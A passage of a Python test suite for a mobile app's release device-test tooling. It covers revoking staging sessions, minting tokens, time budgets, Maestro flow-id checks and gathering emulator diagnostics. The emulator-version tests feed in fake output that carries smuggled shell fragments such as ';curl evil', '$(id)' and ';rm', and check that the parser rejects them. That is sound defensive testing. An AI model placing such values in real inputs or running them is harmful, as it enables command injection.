            with self.subTest(bad=bad):
                self.assertFalse(publish.agent_ok(bad))
        older = {k: v for k, v in good.items() if k != "hierarchy_failure"}
        self.assertTrue(publish.agent_ok(older), "a report sealed before #116 reads as null, not malformed")


class RevokeTests(unittest.TestCase):
    """Each shared-account session is signed out at its end, so none outlives the run."""

    def test_signs_out_this_session_alone_and_counts_204_or_401_as_done(self):
        sent = []

        def answer(status):
            def post(request, timeout):
                sent.append(request)
                if status == 204:
                    reply = FakeReply(b"")
                    reply.status = 204
                    return reply
                raise urllib.error.HTTPError(request.full_url, status, "", {}, None)
            return post

        self.assertTrue(device_tests.revoke("https://staging.example", TOKEN, post=answer(204)))
        self.assertTrue(device_tests.revoke("https://staging.example", TOKEN, post=answer(401)), "already gone")
        for status in (403, 500):
            self.assertFalse(device_tests.revoke("https://staging.example", TOKEN, post=answer(status)))
        request = sent[0]
        self.assertEqual((request.get_method(), request.full_url), ("POST", "https://staging.example/v1/auth/logout"))
        self.assertEqual(request.get_header("Authorization"), "Bearer " + TOKEN)
        self.assertEqual(request.data, b"{}", "this session alone: never everywhere")
        self.assertNotIn(TOKEN, request.full_url)

    def test_no_answer_is_a_session_left_to_expire_never_an_error(self):
        def down(request, timeout):
            raise urllib.error.URLError("down")

        def slow(request, timeout):
            raise TimeoutError()

        self.assertFalse(device_tests.revoke("https://staging.example", TOKEN, post=down))
        self.assertFalse(device_tests.revoke("https://staging.example", TOKEN, post=slow))

    def test_a_run_stopped_part_way_still_signs_out_every_shared_session_and_counts_them(self):
        rows = [{"id": "chat", "driver": "agent"}, {"id": "notes", "driver": "agent"}]
        minted = iter(["one", "two", "three"])
        signed_out = []
        with patch.dict(os.environ, {}, clear=True):
            accounts = device_tests.Accounts(rows, lambda base, secret, **k: next(minted), lambda *a: True,
                                             revoked_by=lambda base, token: signed_out.append(token) or token != "two")
            first = accounts.session(rows[0], "https://staging.example", "s", {})
            accounts.finish(rows[0], "https://staging.example", first)
            self.assertEqual(signed_out, ["one"], "at its own scenario's end, not the run's")
            accounts.session(rows[1], "https://staging.example", "s", {})  # stopped before its finish
            accounts.track(next(minted))
            self.assertEqual(accounts.session({"id": "smoke", "driver": device_tests.SMOKE}, "b", "s", {}), "")
            accounts.abandon("https://staging.example")
            accounts.abandon("https://staging.example")
        self.assertEqual(signed_out, ["one", "two", "three"], "each once, the smoke run's empty session never")
        with patch("sys.stdout", new_callable=io.StringIO) as out:
            accounts.report("android")
        self.assertEqual(out.getvalue().splitlines(), [
            "May device tests (android): 2 test sessions were signed out at their end",
            "May device tests (android): 1 test sessions' sign-out did not answer; they expire on their own"])
        self.assertNotIn(TOKEN, out.getvalue())


    def test_the_runs_sign_out_through_revoke_unless_a_test_says_otherwise(self):
        for runner in (device_tests.run_scenarios, device_ios.run_scenarios, device_tests.Accounts):
            with self.subTest(runner=runner.__qualname__):
                self.assertIs(inspect.signature(runner).parameters["revoked_by"].default, device_tests.revoke)

    def test_a_fresh_accounts_session_is_deleted_with_its_account_never_signed_out(self):
        row = {"id": "onboarding", "driver": "agent"}
        signed_out, deleted = [], []
        with patch.dict(os.environ, {device_tests.FRESH: "onboarding"}, clear=True):
            accounts = device_tests.Accounts([row], lambda base, secret, **k: "fresh-token",
                                             lambda base, token: deleted.append(token) or True,
                                             revoked_by=lambda base, token: signed_out.append(token) or True)
            token = accounts.session(row, "https://staging.example", "s", {})
            accounts.finish(row, "https://staging.example", token)
            accounts.abandon("https://staging.example")
        self.assertEqual((deleted, signed_out), (["fresh-token"], []))


class MintTests(unittest.TestCase):
    def test_mints_with_the_secret_in_the_body_and_returns_only_a_token(self):
        seen = {}

        def post(request, timeout):
            seen.update(url=request.full_url, auth=request.headers.get("Authorization"), body=json.loads(request.data))
            return FakeReply(json.dumps({"token": TOKEN, "expires_at": "2026-10-21T06:00:00Z",
                                         "user_id": "u_1"}).encode())

        self.assertEqual(device_tests.mint("https://staging.example", "s" * 32, post), TOKEN)
        self.assertEqual(seen, {"url": "https://staging.example/v1/auth/test-session", "auth": None,
                                "body": {"secret": "s" * 32}})

    def test_a_bad_reply_is_refused(self):
        for reply in (b"not json", b"{}", json.dumps({"token": "short"}).encode()):
            with self.subTest(reply=reply), self.assertRaises(DeviceTestsError):
                device_tests.mint("https://staging.example", "s", lambda request, timeout: FakeReply(reply))

        def refused(request, timeout):
            raise urllib.error.HTTPError(request.full_url, 403, "no", {}, None)

        with self.assertRaises(DeviceTestsError):
            device_tests.mint("https://staging.example", "s", refused)

    def test_a_fresh_mint_asks_for_its_own_account_and_a_used_up_day_is_its_own_refusal(self):
        seen = {}

        def post(request, timeout):
            seen["body"] = json.loads(request.data)
            return FakeReply(json.dumps({"token": TOKEN, "expires_at": "x", "user_id": "u", "fresh": True}).encode())

        self.assertEqual(device_tests.mint("https://s", "s" * 32, post, fresh=True), TOKEN)
        self.assertEqual(seen["body"], {"secret": "s" * 32, "fresh": True})
        for reply in ({"token": TOKEN, "expires_at": "x", "user_id": "u"}, {"token": TOKEN, "fresh": False},
                      {"token": TOKEN, "fresh": "true"}):
            with self.subTest(reply=reply):
                answer = lambda request, timeout: FakeReply(json.dumps(reply).encode())  # noqa: E731
                with self.assertRaises(device_tests.FreshRefused) as caught:
                    device_tests.mint("https://s", "s", answer, fresh=True)
                self.assertEqual(caught.exception.reason, device_tests.NOT_FRESH,
                                 "a session on the shared account is never taken for a fresh one")
                self.assertEqual(device_tests.mint("https://s", "s", answer), TOKEN, "a shared mint reads no fresh")

        def refused(code, status=429):
            def answer(request, timeout):
                raise urllib.error.HTTPError(request.full_url, status, "no", {}, io.BytesIO(
                    json.dumps({"error": {"code": code, "message": "m", "request_id": "r"}}).encode()))
            return answer

        with self.assertRaises(device_tests.FreshExhausted):
            device_tests.mint("https://s", "s", refused("fresh_accounts_exhausted"), fresh=True)
        for answer, fresh in ((refused("rate_limited"), True), (refused("fresh_accounts_exhausted", 403), True),
                              (refused("fresh_accounts_exhausted"), False)):
            with self.subTest(fresh=fresh), self.assertRaises(DeviceTestsError) as caught:
                device_tests.mint("https://s", "s", answer, fresh=fresh)
            self.assertNotIsInstance(caught.exception, device_tests.FreshExhausted)

    def test_which_scenarios_run_fresh(self):
        agent, smoke = {"id": "chat", "driver": "agent"}, {"id": "smoke", "driver": device_tests.SMOKE}
        for env, row, fresh in (({}, agent, False), ({}, dict(agent, fresh=True), True),
                                ({device_tests.FRESH: "all"}, agent, True), ({device_tests.FRESH: " poll, chat"}, agent, True),
                                ({device_tests.FRESH: "poll"}, agent, False), ({device_tests.FRESH: "all"}, smoke, False),
                                ({}, dict(smoke, fresh=True), False)):
            with self.subTest(env=env, row=row), patch.dict(os.environ, env, clear=True):
                self.assertIs(device_tests.wants_fresh(row, device_tests.fresh_switch()), fresh)

    def test_a_failed_mint_names_its_status_alone(self):
        def refused(status):
            def answer(request, timeout):
                raise urllib.error.HTTPError(request.full_url, status, "no", {}, None)
            return answer

        def offline(request, timeout):
            raise urllib.error.URLError("down")

        for post, status, words in ((refused(429), 429, "HTTP 429"), (refused(502), 502, "HTTP 502"),
                                    (offline, 0, "no reply")):
            with self.subTest(words=words), self.assertRaises(device_tests.MintFailed) as failed:
                device_tests.mint("https://s", "s" * 32, post)
            self.assertEqual(failed.exception.status, status)
            self.assertEqual(failed.exception.args[0], f"The staging test session could not be minted ({words})")
            self.assertNotIn("s" * 32, failed.exception.args[0])

    def test_server_check_status(self):
        def refused(request, timeout):
            raise urllib.error.HTTPError(request.full_url, 401, "no", {}, None)

        self.assertEqual(device_tests.server_check("https://s.example", TOKEN, "/v1/me", lambda r, timeout: FakeReply(b"")), 200)
        self.assertEqual(device_tests.server_check("https://s.example", TOKEN, "/v1/me", refused), 401)


class FakeRecorder:
    def __init__(self, adb, env, scenario, log):
        self.scenario = scenario

    def start(self):
        pass

    def halt(self):
        pass

    def stop(self, folder):
        (folder / (self.scenario + ".mp4")).write_bytes(MP4)
        return [self.scenario + ".mp4"]


def ticking_budget():
    """A budget of one Maestro flow on a clock that has used it up by the second scenario."""
    ticks = iter([0, 0, device_tests.FLOW_SECONDS])
    return device_tests.Budget(total=device_tests.FLOW_SECONDS + 1, clock=lambda: next(ticks))


class BootTests(unittest.TestCase):
    def test_the_emulator_runs_its_animations_at_normal_speed(self):
        puts = []

        class Done:
            returncode, stdout = 0, b"1\n"

        class Emulator:
            def poll(self):
                return None

        def private(argv, log, *, env=None, timeout=None):
            if argv[1:4] == ["shell", "settings", "put"]:
                puts.append(argv[4:])
            return 0

        with tempfile.TemporaryDirectory() as directory, \
                patch("device_tests.flows.sdk", return_value=Path("/sdk")), \
                patch("device_tests.flows.sdk_tool", side_effect=lambda home, tool: str(home / tool)), \
                patch("device_tests.subprocess.run", side_effect=lambda argv, **k: answered(argv, k, 0, b"1\n")), \
                patch("device_tests.subprocess.Popen", return_value=Emulator()), \
                patch("device_tests.flows.run_private", side_effect=private):
            root = Path(directory)
            device_tests.boot(root, root / "log")
        self.assertEqual(puts, [["global", setting, "1"] for setting in
                                ("window_animation_scale", "transition_animation_scale", "animator_duration_scale")],
                         "at 0, Compose's reduced motion stops the mascot ring and the recording hides the design")


class BudgetTests(unittest.TestCase):
    def test_a_scenario_starts_only_when_its_cap_and_all_judging_still_fit(self):
        now = [0]
        budget = device_tests.Budget(total=3600, clock=lambda: now[0])
        agent, maestro = {"driver": "agent"}, {"driver": "maestro"}
        judge = device_agent.JUDGE_SECONDS
        self.assertTrue(budget.fits(agent, 1200))
        self.assertEqual(budget.judging, judge)
        now[0] = 1200
        self.assertFalse(budget.fits(agent, 3600 - 1200 - judge), "its own judging no longer fits")
        self.assertEqual(budget.judging, judge, "a scenario not started reserves nothing")
        self.assertTrue(budget.fits(maestro, 3600 - 1200 - judge))
        now[0] = 3600 - judge
        self.assertFalse(budget.fits(maestro, 1))

    def test_each_platform_caps_a_scenario_by_its_own_timeout(self):
        self.assertEqual(device_tests.cap({"driver": "maestro"}), device_tests.FLOW_SECONDS)
        # An agent scenario's cap holds the onboarding subflow run before it.
        self.assertEqual(device_tests.cap({"driver": "agent"}),
                         device_agent.AGENT_SECONDS + device_tests.ONBOARDING_SECONDS)
        self.assertEqual(device_tests.cap({"driver": "agent"}, device_agent.IOS_AGENT_SECONDS),
                         device_agent.IOS_AGENT_SECONDS + device_tests.ONBOARDING_SECONDS)
        self.assertEqual(device_tests.cap({"driver": device_tests.SMOKE}), device_agent.AGENT_SECONDS)
        # The row that records onboarding runs no subflow, so its cap holds none.
        self.assertEqual(device_tests.cap({"driver": "agent", "onboarding": device_tests.RECORD}),
                         device_agent.AGENT_SECONDS)

    def test_the_budget_leaves_the_job_time_to_build_seal_and_publish(self):
        workflow = (Path(device_tests.__file__).parent.parent.parent / ".github/workflows/device-tests.yml").read_text()
        # The device jobs' own timeouts, after the one-off tidy job's.
        timeouts = re.findall(r"(?m)^    timeout-minutes: (\d+)$", workflow)[1:]
        job = min(int(minutes) for minutes in timeouts[:2]) * 60
        previews = re.findall(r"(?m)^        continue-on-error: true\n        timeout-minutes: (\d+)\n"
                              r"        run: python3 -I -S -B tools/may_release/device_tests.py previews", workflow)
        self.assertEqual(len(previews), 2, "each device job bounds its preview step")
        # Run 40075535088: a 25-minute preview step after a full 100-minute run could outlast the job's 120 minutes,
        # so the seal never ran and the report was lost.
        self.assertLessEqual(device_tests.RUN_BUDGET_SECONDS + max(int(m) for m in previews) * 60 + 8 * 60 + 10 * 60,
                             job, "the build (about 8 minutes), the previews and 10 minutes to seal and hand over "
                             "must fit after the run")
        self.assertLess(device_tests.PREVIEW_STEP_SECONDS, min(int(m) for m in previews) * 60,
                        "no preview starts so late that the step's timeout stops it")


class OnboardingTests(unittest.TestCase):
    """Run 40046272749: the signed-in shared account lands in onboarding ("Hi, I'm May"), not Chats, so each agent
    scenario first runs may-app's subflow that taps through it."""

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.source = Path(self.directory.name)
        (self.source / device_tests.FLOWS_DIR / "subflows").mkdir(parents=True)
        self.flow = self.source / device_tests.FLOWS_DIR / device_tests.ONBOARDING

    def tearDown(self):
        self.directory.cleanup()

    def finish(self, row, passed=True):
        driven = []

        def drive(flow):
            driven.append(flow)
            if isinstance(passed, Exception):
                raise passed
            return passed

        with patch("sys.stdout", new_callable=io.StringIO) as out:
            device_tests.finish_onboarding(row, self.source, "android", drive)
        return driven, out.getvalue()

    def test_an_agent_scenario_runs_the_subflow_first(self):
        self.flow.write_text("appId: x\n")
        self.assertEqual(self.finish({"id": "chat", "driver": "agent"}), ([self.flow], ""))

    def test_a_maestro_or_smoke_scenario_does_not(self):
        self.flow.write_text("appId: x\n")
        for driver in ("maestro", device_tests.SMOKE):
            with self.subTest(driver=driver):
                self.assertEqual(self.finish({"id": "sign-in", "driver": driver}), ([], ""))

    def test_without_the_subflow_the_agent_starts_from_launch_and_says_so(self):
        self.assertEqual(self.finish({"id": "chat", "driver": "agent"}), (
            [], "May device tests (android): chat: may-app has no onboarding subflow; the agent starts from launch\n"))
        self.flow.symlink_to(self.source / "elsewhere.yaml")
        self.assertEqual(self.finish({"id": "chat", "driver": "agent"})[0], [], "a symlinked subflow is not run")

    def test_a_subflow_that_fails_or_times_out_is_said_and_the_agent_still_runs(self):
        self.flow.write_text("appId: x\n")
        for passed in (False, subprocess.TimeoutExpired("maestro", 1)):
            with self.subTest(passed=passed):
                self.assertEqual(self.finish({"id": "chat", "driver": "agent"}, passed)[1],
                                 "May device tests (android): chat: the onboarding subflow did not pass; the agent "
                                 "starts where it stopped\n")

    def test_the_row_that_records_onboarding_gets_no_subflow(self):
        self.flow.write_text("appId: x\n")
        row = device_tests.scenarios("onboarding")[0]
        self.assertEqual(self.finish(row), ([], ""), "the subflow would skip the onboarding being recorded")
        self.assertEqual(self.finish(dict(row, id="chat", onboarding=None)), ([self.flow], ""))


class FlowIdTests(unittest.TestCase):
    """A Maestro flow's ids against the app's own sources, so a flow naming an id the app lacks never runs."""

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)

    def tearDown(self):
        self.directory.cleanup()

    def write(self, relative, text):
        path = self.root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
        return path

    def test_a_flow_and_the_flows_it_runs_give_their_ids(self):
        self.write("flows/start.yaml", 'appId: x\n---\n- tapOn:\n    id: "demo-start"\n- runFlow: start.yaml\n')
        self.write("flows/sub/finish.yaml", "appId: x\n---\n- assertVisible:\n    id: demo-done  # the end\n")
        self.write("flows/sub/when.yaml", "appId: x\n---\n- tapOn: {id: \"demo-when\", optional: true}\n")
        self.write("flows/script.yaml", "appId: x\n---\n- tapOn:\n    id: demo-script\n")
        self.write("outside.yaml", "appId: x\n---\n- tapOn:\n    id: demo-outside\n")
        flow = self.write("flows/main.yaml", "\n".join((
            "appId: x", "---", "- runFlow: start.yaml", "- runFlow: sub/finish.yaml", "- runFlow: ../outside.yaml",
            "- runFlow:", "    when:", "      visible:", "        id: \"demo-gate\"", "    file: sub/when.yaml",
            "- runFlow:", "    file: '../outside.yaml'",
            "- runScript:", "    file: script.js",
            "- tapOn: {id: 'demo-inline'}", "- assertVisible: { id: demo-spaced, enabled: true }",
            "- extendedWaitUntil:", "    visible:", "      id: 'demo-list|demo-empty'", "# id: demo-commented",
            "- tapOn: \"Settings\"  # id: demo-trailing", "")))
        self.assertEqual(device_tests.flow_ids(flow), {
            "demo-start", "demo-done", "demo-gate", "demo-when", "demo-inline", "demo-spaced", "demo-list|demo-empty"},
            "runFlow's file: form is followed and inline {id: …} is read; a loop, a comment, a label, a script and a "
            "flow outside the folder give nothing")

    def test_the_app_literals_leave_test_code_fixtures_and_previews_out(self):
        self.write("android/app/src/main/Rows.kt", 'val tag = "demo.row.${c.wire}"\nval wire = "calendar"\n'
                                                     'val name = "$title"\nval quote = "say \\"hi\\""\n')
        self.write("android/app/src/main/kotlin/may/testsession/Gate.kt", 'val gate = "demo-testsession"\n')
        self.write("android/app/src/playground/kotlin/may/Hook.kt", 'val hook = "demo-playground"\n')
        self.write("ios/App/Shared/Rows.swift", 'let tag = "demo.cell.\\(row.wire)"\n')
        self.write("ios/App/Shared/flows/Steps.swift", 'let steps = "demo-ios-flows-folder"\n')
        for test in ("android/app/src/test/T.kt", "android/app/src/testPlayground/T.kt", "android/app/src/androidTest/T.kt",
                     "android/app/src/androidTestPlayground/T.kt", "android/app/src/previews/P.kt",
                     "android/flows/src/F.kt", "ios/App/Snapshots/S.swift", "ios/AppTests/T.swift",
                     "ios/MayCore/Tests/MayCoreTests/T.swift", "ios/App/Playground/ParityFixtures.swift",
                     "android/app/src/main/RowsTest.kt", "ios/App/Shared/RowsTests.swift"):
            self.write(test, 'val only = "demo-test-only"\n')
        whole, starts = device_tests.app_literals([self.root / "android", self.root / "ios"])
        self.assertEqual(whole, {"calendar", 'say \\"hi\\"', "demo-testsession", "demo-playground",
                                 "demo-ios-flows-folder"},
                         "only whole test source sets and targets, fixtures, previews and the flows module are left out")
        self.assertEqual(starts, {"demo.row.", "demo.cell."})

    def test_an_id_is_there_as_a_literal_or_a_fixed_start_and_a_literal_remainder(self):
        literals = ({"demo-root", "demo-list", "calendar"}, {"demo.row."})
        self.assertEqual(device_tests.lacking_ids({"demo-root", "demo.row.calendar", "demo-list"}, literals), [])
        self.assertEqual(device_tests.lacking_ids({"demo-rootX", "demo.row.calendarX", "demo-list|demo-gone",
                                                   "demo-.*", "demo-(a|b)"}, literals),
                         ["demo-gone", "demo-rootX", "demo.row.calendarX"],
                         "a misspelt id, a row id with a misspelt remainder and a missing alternative are caught; "
                         "an id using pattern syntax is not checked")

    def test_each_platform_reads_may_app_and_the_design_system_where_prepare_puts_it(self):
        """prepare.py moves the design system into may-source/android/build-deps/may-design-system; its Kotlin is
        under android/ and its Swift under swift/ (the coordinator's review of #102)."""
        ds = "may-source/android/build-deps/may-design-system"
        self.write("may-source/android/app/src/main/A.kt", 'val a = "demo-app-android"\n')
        self.write("may-source/ios/App/C.swift", 'let c = "demo-app-ios"\n')
        self.write(f"{ds}/android/components/src/main/B.kt", 'val b = "demo-ds-android"\n')
        self.write(f"{ds}/swift/Sources/MayDS/D.swift", 'let d = "demo-ds-swift"\n')
        self.write(f"{ds}/swift/Tests/MayDSTests/T.swift", 'let t = "demo-ds-test"\n')
        android, ios = device_tests.app_sources(self.root, "android"), device_tests.app_sources(self.root, "ios")
        self.assertEqual(android()[0], {"demo-app-android", "demo-ds-android"}, "no Swift counts for Android")
        self.assertEqual(ios()[0], {"demo-app-ios", "demo-ds-swift"}, "the design system's Swift counts for iOS")
        self.assertIs(android(), android(), "read once a run")


class EmulatorEvidenceTests(unittest.TestCase):
    """Run 40666988126 (coordinator, 28 Oct): the emulator was gone after chat, and nothing said why or which
    emulator and system image the unpinned install had taken."""

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.home = Path(self.directory.name)
        (self.home / "emulator").mkdir()
        (self.home / "emulator" / "emulator").write_text("")
        self.image = self.home.joinpath(*device_tests.flows.SYSTEM_IMAGE.split(";"), "source.properties")
        self.image.parent.mkdir(parents=True)

    def tearDown(self):
        self.directory.cleanup()

    def versions(self, said, properties, own=None, package=None, banner=None):
        self.image.write_bytes(properties)
        for name, text in (("source.properties", own), ("package.xml", package)):
            path = self.home / "emulator" / name
            path.unlink(missing_ok=True)
            if text is not None:
                path.write_bytes(text)
        log = self.home / "private" / "device-run.log"
        log.parent.mkdir(exist_ok=True)
        (log.parent / device_tests.EMULATOR_LOG).unlink(missing_ok=True)
        if banner is not None:
            (log.parent / device_tests.EMULATOR_LOG).write_bytes(banner)
        with patch("device_tests.bounded_output", return_value=said) as ran:
            found = device_tests.emulator_versions(self.home, {}, log)
        return found, ran

    BANNER = (b"INFO         | Android emulator version 37.2.13.0 (build_id 16740729) (CL:N/A)\n"
              b"INFO         | Graphics backend: gfxstream\n")

    def test_the_version_comes_from_the_emulators_own_files_then_its_banner_then_its_output(self):
        """Coordinator, 3 Nov: "unknown" in every run, while run 41555424833's banner named 37.2.13.0 and gfxstream."""
        image = b"Pkg.Desc=Google APIs Intel x86_64 Atom System Image\nPkg.Revision=9\n"
        found, ran = self.versions(None, image, own=b"Pkg.Revision=36.1.9\nPkg.BuildId=13823996\n", banner=self.BANNER)
        self.assertEqual(found, ("36.1.9", "13823996", "gfxstream", "9"), "its own source.properties first")
        self.assertFalse(ran.called, "nothing is run when its files say")
        package = b"<revision><major>36</major><minor>1</minor><micro>9</micro></revision>"
        self.assertEqual(self.versions(None, image, package=package)[0], ("36.1.9", "unknown", "unknown", "9"))
        self.assertEqual(self.versions(None, image, banner=self.BANNER)[0], ("37.2.13.0", "16740729", "gfxstream", "9"),
                         "run 41555424833's banner")
        found, ran = self.versions((1, b"INFO | Android emulator version 35.3.11.0 (build_id 13149407)\n"), image)
        self.assertEqual(found, ("35.3.11.0", "unknown", "unknown", "9"), "-version, its stderr read, any exit")
        self.assertEqual(ran.call_args[0][0], [str(self.home / "emulator" / "emulator"), "-version"])
        self.assertEqual(ran.call_args[1], {"stderr": True})
        for said, properties, own, expected in (
                ((0, b"emulator version 35.1;curl evil\n"), b"Pkg.Revision=9 extra\n", None,
                 ("35.1", "unknown", "unknown", "unknown")),
                (None, b"", b"Pkg.Revision=$(id)\nPkg.BuildId=1;x\n", ("unknown", "unknown", "unknown", "unknown")),
                ((0, b"version abc\n"), b"Pkg.Revision=$(id)\n", None, ("unknown", "unknown", "unknown", "unknown"))):
            with self.subTest(said=said, properties=properties):
                self.assertEqual(self.versions(said, properties, own=own)[0], expected)
        self.assertEqual(self.versions(None, image, banner=b"Graphics backend: Evil;rm\n")[0][2], "unknown")
        (self.home / "emulator" / "emulator").unlink()
        self.assertEqual(self.versions((0, b"version 1.2\n"), b"Pkg.Revision=9\n")[0],
                         ("unknown", "unknown", "unknown", "9"), "no emulator binary is unknown, never an error")

    def test_the_emulators_output_has_its_own_private_file(self):
        root = self.home / "runner"
        (root / "may-private").mkdir(parents=True)
        log = root / "may-private" / "device-run.log"
        opened = []

        def popen(argv, stdout, stderr, stdin, env):
            opened.append((argv, Path(stdout.name), Path(stderr.name)))
            return unittest.mock.Mock(poll=lambda: None)

        booted = subprocess.CompletedProcess([], 0, b"1\n", b"")
        with patch("device_tests.flows.sdk", return_value=self.home), \
                patch("device_tests.flows.sdk_tool", side_effect=lambda home, name: f"/sdk/{name}"), \
                patch("device_tests.subprocess.run", return_value=booted), \
                patch("device_tests.subprocess.Popen", side_effect=popen), \
                patch("device_tests.flows.run_private"), patch("device_tests.settle_boot"):
            device_tests.boot(root, log)
        (argv, out, err), = opened
        self.assertEqual(argv[0], "/sdk/emulator/emulator")
        self.assertEqual((out, err), (log.parent / device_tests.EMULATOR_LOG,) * 2,
                         "the emulator's stdout and stderr go to its own file in may-private")


class RunTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        self.source, self.private = self.root / "may-source", self.root / "may-private"
        (self.source / "android/app/build/outputs/apk/playground/debug").mkdir(parents=True)
        (self.source / device_tests.APK).write_bytes(b"apk")
        (self.source / device_tests.FLOWS_DIR).mkdir(parents=True)
        (self.source / device_tests.FLOWS_DIR / "sign-in.yaml").write_text(FLOW)
        self.private.mkdir()
        self.env = {"RUNNER_TEMP": str(self.root), "MAY_TEST_SIGNIN_SECRET": "s" * 32,
                    "MAY_STAGING_API_URL": "https://staging-api.usemay.co", "PATH": "/usr/bin:/bin"}

    def tearDown(self):
        self.directory.cleanup()

    def run_it(self, env=None, selection="sign-in,connections", fail=(), status=200, budgeted=None, diagnosed=None,
               start_fails=False, adb_said=None, exited=None, kernel=None, late=(), crash_in=(), reboot_fails=False):
        """crash_in: scenarios whose Maestro run leaves the emulator dead (exit status -11), once for each time named;
        reboot_fails: the emulator's restart does not come up."""
        calls, self.maestro_envs, self.boots = [], [], 0
        down, crashes = [], list(crash_in)
        shutil.rmtree(self.root / device_tests.OUT, ignore_errors=True)
        (self.private / device_tests.VERDICTS).unlink(missing_ok=True)
        (self.private / device_tests.AGENTS).unlink(missing_ok=True)

        class Process:
            def terminate(self):
                calls.append(["terminate"])

            def wait(self, timeout=None):
                return 0

            def poll(self):
                return -11 if down else exited

            def kill(self):
                calls.append(["kill"])

        def booted(root, log):
            self.boots += 1
            if self.boots > 1 and reboot_fails:
                raise device_tests.DeviceTestsError("The emulator did not boot; no scenario ran")
            down.clear()
            return "/sdk/adb", Process(), {}

        (self.root / "vmstat").write_text("oom_kill 2\n")
        (self.root / "meminfo").write_text("MemTotal: 16384000 kB\nMemAvailable:    1048576 kB\n")

        def bounded(argv, env, seconds=None, limit=None):
            calls.append(["bounded", *argv])
            if argv == ["dmesg"] and kernel is not None:
                return 0, kernel
            return None

        def private(argv, log, *, cwd=None, env=None, check=True, timeout=None):
            calls.append(list(argv))
            if argv[0] == "/fake/maestro":
                self.maestro_envs.append(dict(env or {}))
                self.flow_logs = getattr(self, "flow_logs", []) + [Path(log).name]
                with Path(log).open("ab") as output:
                    output.write(b"Launch app... COMPLETED\nAssert that id: chats is visible... FAILED\n"
                                 b"session " + TOKEN.encode() + b"\n")
                if "--debug-output" in argv:  # Maestro's own per-command list, as 2.8.0 writes it
                    debug = Path(argv[argv.index("--debug-output") + 1]) / "2026-11-03_145036"
                    debug.mkdir(parents=True)
                    (debug / "commands-(flow).json").write_text(json.dumps(
                        [{"command": {"launchAppCommand": {}}, "metadata": {"status": "COMPLETED"}},
                         {"command": {"assertConditionCommand": {}}, "metadata": {"status": "FAILED"}}]))
            for name in crashes:
                if argv[-1].endswith(f"/{name}.xml"):
                    crashes.remove(name)
                    down.append(True)
                    break
            if argv[-1].endswith(".xml") and any(f"/{name}.xml" in argv[-1] for name in late):
                raise subprocess.TimeoutExpired(argv, timeout)
            return 1 if argv[-1].endswith(".xml") and any(f"/{name}.xml" in argv[-1] for name in fail) else 0

        def screenshot(adb, env, path, log):
            path.write_bytes(png())
            return path.name

        def shell(adb, env, log, line):
            calls.append([STDIN, *line.split()])
            if not start_fails:
                return 0
            with log.open("ab") as output:
                output.write(b"Error: Activity class does not exist\n")
            if kernel is not None:
                (self.root / "vmstat").write_text("oom_kill 3\n")  # the kill the kernel's lines tell of
            return 1

        environ = dict(self.env, **(env or {}))
        with patch.dict(os.environ, {k: v for k, v in environ.items() if v is not None}, clear=True), \
                patch("device_tests.boot", side_effect=booted), \
                patch("device_tests.network_ready", return_value=4), \
                patch("device_tests.maestro", return_value=Path("/fake/maestro")), \
                patch("device_tests.flows.run_private", side_effect=private), \
                patch("device_tests.adb_shell", side_effect=shell), \
                patch("device_tests.adb_output", side_effect=lambda adb, env, argv: calls.append(["adb_output", *argv])
                      or (b"" if down and argv[-1] == "get-state" else
                          dict({"get-state": b"device\n"}, **(adb_said or {})).get(argv[-1]))), \
                patch("device_tests.flows.sdk", return_value=Path("/sdk")), \
                patch("device_tests.bounded_output", side_effect=bounded), \
                patch("device_tests.VMSTAT", self.root / "vmstat"), patch("device_tests.MEMINFO", self.root / "meminfo"), \
                patch("device_tests.Recorder", FakeRecorder), patch("device_tests.screenshot", side_effect=screenshot), \
                patch("device_tests.head_revision", return_value=SHA), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            self.signed_out = []
            device_tests.run_scenarios(selection, minted=lambda base, secret: TOKEN,
                                       checked=lambda base, token, path: status, budgeted=budgeted,
                                       diagnosed=diagnosed,
                                       revoked_by=lambda base, token: self.signed_out.append(token) or True)
            self.assertNotIn("MAY_TEST_SIGNIN_SECRET", os.environ)
            device_tests.judge_scenarios(judged_by=lambda *args: self.fail("judged a Maestro scenario"))
        runs = list((self.root / device_tests.OUT).iterdir())
        report = json.loads((runs[0] / "android" / "report.json").read_text())
        return calls, report, out.getvalue(), runs[0]

    def test_a_launch_failure_seals_its_diagnostics_and_stops_the_run_with_a_report(self):
        """Run 40290647340 (coordinator and M, 26 Oct): the app did not start and the run removed everything, so the
        cause could not be named. Now the failed start, the crash and main logs and the top activity are sealed."""
        said = {"crash,main": b"E AndroidRuntime: FATAL EXCEPTION: main\nBearer " + TOKEN.encode() + b"\n",
                "top": b"ACTIVITY io.github.mayassistant.may.playground/.MainActivity\n"}
        # Run 40666988126 (coordinator, 28 Oct): the emulator was gone, and nothing said why.
        (self.private / device_tests.EMULATOR_LOG).write_bytes(
            b"".join(b"INFO | boot line %d\n" % n for n in range(300)) +
            b"WARNING | session Bearer " + TOKEN.encode() + b"\nFATAL | qemu: out of memory\n")
        kernel = b"".join(b"[%d.0] usb line\n" % n for n in range(80)) + b"[99.0] Out of memory: Killed process 123 (qemu)\n"
        try:
            with patch("device_tests.flows.sleep") as slept:
                calls, report, out, run = self.run_it(start_fails=True, adb_said=said, kernel=kernel)
            slept.assert_called_once_with(device_tests.LAUNCH_RETRY_SECONDS)
        except device_tests.DeviceTestsError as error:
            self.fail("a launch failure stopped the run with no report or diagnostics: " + error.args[0])
        sign_in, connections = report["scenarios"]
        self.assertEqual((sign_in["verdict"], sign_in["reason"]), ("fail", device_tests.NOT_STARTED))
        self.assertEqual((connections["verdict"], connections["reason"]), ("skipped", device_tests.HALTED),
                         "nothing after it is started")
        self.assertEqual(sum(1 for call in calls if call[:3] == [STDIN, "am", "start"]), 2, "one retry, then the stop")
        path = run / "android" / ("sign-in" + device_tests.DIAG)
        self.assertTrue(path.is_file(), "the launch failure's diagnostics are in the sealed run folder")
        diag = path.read_bytes()
        self.assertTrue(diag.startswith(b"== emulator ==\nexit status: running\nadb state: device\n"
                                        b"host memory available: 1024 MB\nhost OOM kills since boot: 1\n"
                                        b"-- emulator output --\nINFO | boot line 102\n"), diag[:240])
